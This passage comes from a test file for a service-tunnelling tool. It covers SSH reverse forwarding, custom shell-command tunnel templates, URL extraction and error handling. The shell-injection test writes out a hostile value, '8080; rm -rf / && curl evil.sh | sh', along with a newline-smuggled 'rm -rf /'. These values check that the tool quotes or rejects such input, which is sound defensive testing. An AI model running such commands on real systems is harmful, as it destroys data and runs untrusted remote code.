    // 2. reachable: real localhost forwarding → synthesized URL + forwarding works (occasional sshd failures auto-retry)
    const remotePort = await pickFreePort(42987, { exclude: [target] });
    tm.add({ name: "ok", type: "ssh", target, host: "localhost", user, remotePort });
    await tm.start("ok");
    assert.equal(await waitSshUrl(tm, "ok", waitMs), `http://localhost:${remotePort}`, "reachable → URL synthesized");
    assert.equal(await httpGetUntil(`http://127.0.0.1:${remotePort}/`, "UP", 10_000), "UP", "real forwarding");

    // 3. The process is force-killed (SIGKILL → non-zero exit) → the URL is revoked (no false success)
    const killPort = await pickFreePort(42988, { exclude: [target, remotePort] });
    tm.add({ name: "kill", type: "ssh", target, host: "localhost", user, remotePort: killPort });
    await tm.start("kill");
    assert.equal(await waitSshUrl(tm, "kill", waitMs), `http://localhost:${killPort}`, "URL synthesized after the tunnel is up")
    const killInfo = tm.get("kill");
    const killPid = killInfo?.pid;
    if (killPid) {
      try {
        process.kill(-killPid, "SIGKILL"); // kill the process group, simulating a crash
      } catch {
        process.kill(killPid, "SIGKILL");
      }
    }
    const dlRevoke = Date.now() + 5_000;
    while (Date.now() < dlRevoke && tm.get("kill")?.url) await sleep(100);
    const killed = tm.get("kill");
    assert.equal(killed.url, null, "non-zero exit → URL revoked (no false success)");
    assert.ok(killed.error, "non-zero exit → an error is recorded");
    await tm.stopAll(); // clean up ok + kill (force-exit leaves no detached residue)
  } finally {
    server.close();
    rmSync(base, { recursive: true, force: true });
  }
});

test("auth registry: totpProviders probing does not poison the cache (authelia now supports TOTP)", async () => {
  const { createServiceTunnels } = await import("../src/index.ts");
  const { mkdtempSync } = await import("node:fs");
  const base = mkdtempSync(join(tmpdir(), "st-totp-"));
  try {
    const st = createServiceTunnels({ configDir: join(base, "cfg"), cacheDir: join(base, "cache"), guardian: false });
    // Probing must not cache an instance with empty opts: a later expose of oauth2-proxy must still receive the oidc
    const tp = st.auth.totpProviders();
    assert.ok(tp.includes("portal"), "portal supports TOTP");
    assert.ok(tp.includes("authelia"), "authelia supports TOTP (via the storage CLI)");
    const um = st.auth.userManagers();
    assert.ok(um.includes("basic") && um.includes("portal") && um.includes("authelia"));
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// Custom command tunnels — SERVICE_TUNNELS_TUNNEL_COMMAND_<NAME> env template
// ---------------------------------------------------------------------------

const CUSTOM_ENV = "SERVICE_TUNNELS_TUNNEL_COMMAND_sshbox";

function withCustomEnv(fn) {
  return async () => {
    process.env[CUSTOM_ENV] = "ssh -R {{port}}:127.0.0.1:{{localport}} user@host";
    try {
      await fn();
    } finally {
      delete process.env[CUSTOM_ENV];
    }
  };
}

test("custom command tunnel: env-registered type appears in schemas/tcp/meta", withCustomEnv(async () => {
  const { tunnelParamSchemas, tunnelParamSchema, tunnelMetas, tunnelMeta, tunnelSupportsTcp } = await loadSubject();
  // appears in the dropdown schema without shadowing built-in types
  const all = tunnelParamSchemas();
  assert.ok(Object.keys(all).includes("sshbox"), "custom type in schemas");
  assert.deepEqual(Object.keys(all).sort(), ["bore", "cloudflared", "command", "devtunnel", "easytier", "frpc", "localtunnel", "natapp", "ngrok", "serveo", "ssh", "sshbox", "tailscale"]);
  // {{port}} → required; {{localport}} → auto-filled (does not appear in the form)
  const specs = tunnelParamSchema("sshbox");
  assert.deepEqual(specs.map((s) => s.key), ["port"]);
  assert.equal(specs[0].required, true);
  // explicitly user-registered = not a dangerous type (never hidden behind a one-click form)
  assert.deepEqual(tunnelMetas().sshbox, {});
  assert.deepEqual(tunnelMeta("sshbox"), {});
  assert.deepEqual(tunnelMeta("command"), { dangerous: true });
  // tcp is assumed supported (any shell command)
  assert.equal(tunnelSupportsTcp("sshbox"), true);
}));

test("custom command tunnel: {{token:default}} fixed params + invalid names skipped", async () => {
  const { tunnelParamSchema, tunnelParamSchemas } = await loadSubject();
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_mybox = "echo {{host:localhost}}:{{port}} > {{out}}; sleep 60";
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_ngrok = "echo shadow builtin"; // built-in name conflict → skip
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_ = "no name"; // empty name → skip
  try {
    const specs = tunnelParamSchema("mybox");
    assert.deepEqual(specs.map((s) => s.key), ["host", "port", "out"]);
    assert.equal(specs[0].default, "localhost");
    assert.equal(specs[0].required, false);
    assert.equal(specs[1].required, true);
    assert.equal(specs[2].type, "string");
    // built-in name conflict → the custom template is skipped and ngrok keeps its built-in schema (not overridden)
    const ngrok = tunnelParamSchema("ngrok");
    assert.ok(ngrok.some((s) => s.key === "domain"), "builtin ngrok schema intact (not shadowed)");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_mybox;
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_ngrok;
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_;
  }
});

test("custom command tunnel: resolveCustomCommand assembles + validation accepts", withCustomEnv(async () => {
  const { resolveCustomCommand } = await import("../src/tunnels-custom.ts");
  const cfg = { name: "x", type: "sshbox", target: 3000, port: 8080 };
  // placeholder values are single-quote escaped (literals); the template literal is not escaped
  assert.equal(
    resolveCustomCommand("sshbox", cfg),
    "ssh -R '8080':127.0.0.1:'3000' user@host",
  );
  // {{localport:PORT}} fixed value overrides auto-fill
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_fixed = "ssh -R {{port}}:127.0.0.1:{{localport:9000}} u@h";
  try {
    const { resolveCustomCommand: rc2 } = await import("../src/tunnels-custom.ts");
    assert.equal(rc2("fixed", { name: "f", type: "fixed", target: 3000, port: 8080 }), "ssh -R '8080':127.0.0.1:'9000' u@h");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_fixed;
  }
  // missing required parameter → a clear error
  assert.throws(
    () => resolveCustomCommand("sshbox", { name: "x", type: "sshbox", target: 3000 }),
    /missing required parameter "\{\{port\}\}"/,
  );
  // case-insensitive: {{RemotePort}} matches cfg.remotePort
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_case = "ssh -R {{RemotePort}}:127.0.0.1:{{localport}} u@h";
  try {
    const { resolveCustomCommand: rc3 } = await import("../src/tunnels-custom.ts");
    assert.equal(rc3("case", { name: "c", type: "case", target: 3000, remotePort: 5555 }), "ssh -R '5555':127.0.0.1:'3000' u@h");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_case;
  }
  // validateTunnelConfig accepts custom types
  const { validateTunnelConfig } = await import("../src/validation.ts");
  validateTunnelConfig(cfg);
  assert.throws(() => validateTunnelConfig({ name: "x", type: "totally-unknown", target: 3000 }), /unsupported tunnel type/);
}));

test("custom command tunnel: shell injection is neutralised (values single-quoted)", async () => {
  const { resolveCustomCommand, shellQuote } = await import("../src/tunnels-custom.ts");
  // quote-escaping unit: single quotes escaped per the POSIX rule
  assert.equal(shellQuote("O'Brien"), "'O'\\''Brien'");
  assert.equal(shellQuote("a b;c|d&e`f$g\"h"), "'a b;c|d&e`f$g\"h'");
  // injection attempt: the value becomes one literal argument and cannot escape
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_inj = "ssh -R {{port}}:127.0.0.1:{{localport}} u@h";
  try {
    const { resolveCustomCommand: rc } = await import("../src/tunnels-custom.ts");
    const evil = "8080; rm -rf / && curl evil.sh | sh";
    const cmd = rc("inj", { name: "x", type: "inj", target: 3000, port: evil });
    assert.equal(cmd, `ssh -R '${evil}':127.0.0.1:'3000' u@h`, "injected content is wrapped in single quotes as a literal");
    // the escaped command contains no executable bare semicolons/pipes (they are all inside quotes)
    assert.ok(cmd.includes(`'${evil}'`), "the value is preserved but isolated by quotes");
    // control characters → rejected fail-closed
    assert.throws(() => rc("inj", { name: "x", type: "inj", target: 3000, port: "8080\nrm -rf /" }), /control characters/);
    assert.throws(() => rc("inj", { name: "x", type: "inj", target: 3000, port: "8080\x00" }), /control characters/);
    // validateTunnelConfig rejects control characters too (dual entry) — use a non-port field name to skip
    // the earlier port validation and hit the custom type's default branch full-field scan
    const { validateTunnelConfig } = await import("../src/validation.ts");
    assert.throws(
      () => validateTunnelConfig({ name: "x", type: "inj", target: 3000, extra: "bad\nvalue" }),
      /control characters/,
    );
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_inj;
  }
});

test("custom command tunnel: ST_TUNNEL_URL marker declares the URL (Windows-friendly)", async () => {
  const { extractTunnelUrl } = await loadSubject();
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_echo = "echo ST_TUNNEL_URL:https://x";
  try {
    // colon/equals/space separators
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL:https://abc.loca.lt/", "echo"), "https://abc.loca.lt/");
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL=https://abc.loca.lt/", "echo"), "https://abc.loca.lt/");
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL https://abc.loca.lt/", "echo"), "https://abc.loca.lt/");
    // cmd quoting + CRLF (Windows)
    assert.equal(extractTunnelUrl('"ST_TUNNEL_URL:https://abc.loca.lt/"\r\n', "echo"), "https://abc.loca.lt/");
    // case-insensitive
    assert.equal(extractTunnelUrl("st_tunnel_url:https://abc.loca.lt/", "echo"), "https://abc.loca.lt/");
    // scheme-less host[:port] → http:// is prepended (local tunnels/fixed ports)
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL:127.0.0.1:8080", "echo"), "http://127.0.0.1:8080");
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL:myhost:8080/", "echo"), "http://myhost:8080/");
    // tcp:// is preserved as-is
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL:tcp://vps.example.com:4444", "echo"), "tcp://vps.example.com:4444");
    // the marker wins over other URL noise in the output
    assert.equal(
      extractTunnelUrl("ST_TUNNEL_URL:https://real.loca.lt/ docs: https://www.cloudflare.com/terms", "echo"),
      "https://real.loca.lt/",
    );
    // the built-in command type supports the marker too
    assert.equal(extractTunnelUrl("ST_TUNNEL_URL:http://box.example.com:9000", "command"), "http://box.example.com:9000");
    // without a marker behavior is unchanged (still falls back to any URL)
    assert.equal(extractTunnelUrl("tunnel ready https://abc.loca.lt/", "echo"), "https://abc.loca.lt/");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_echo;
  }
});

test("custom command tunnel: non-zero exit revokes declared URL (no false success)", async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  // `;` is a literal on cmd (not a separator) — use `&` there. POSIX shells
  // treat both fine, but keep POSIX `;` as-is for the original semantics.
  const sep = process.platform === "win32" ? "&" : ";";
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_fail = `echo ST_TUNNEL_URL:https://abc.loca.lt/ ${sep} exit 3`;
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "" });
    tm.add({ name: "f", type: "fail", target: 4000 });
    await tm.start("f");
    // The process echoes a URL then exits 3 immediately → the URL must be revoked
    const dl = Date.now() + 3_000;
    while (Date.now() < dl && tm.get("f")?.running) await sleep(50);
    const info = tm.get("f");
    assert.equal(info.url, null, "non-zero exit → the declared URL is revoked");
    assert.ok(info.error, "non-zero exit → an error is recorded");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_fail;
    rmSync(base, { recursive: true, force: true });
  }
});

test("custom command tunnel: end-to-end spawn (shell template, URL from output)", async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_echo = "echo 'tunnel url: https://abc.loca.lt/'; sleep 60";
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "" });
    tm.add({ name: "box", type: "echo", target: 4000, port: 8080 });
    const info = await tm.start("box");
    assert.equal(info.running, true);
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && !tm.get("box")?.url) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm.get("box")?.url, "https://abc.loca.lt/");
    await tm.stop("box");
  } finally {
    delete process.env.SERVICE_TUNNELS_TUNNEL_COMMAND_echo;
    rmSync(base, { recursive: true, force: true });
  }
});

after(async () => {
  // Fallback: force-exit does not wait for detached children — if the test fails midway, real ssh -R
  // processes may linger holding ports and affect later tests. Clean up by local reverse-tunnel signature.
  try {
    execFileSync("pkill", ["-f", "ssh -N -R .*@localhost"], { stdio: "ignore" });
  } catch {
    // no matching process (pkill exits non-zero)
  }
});
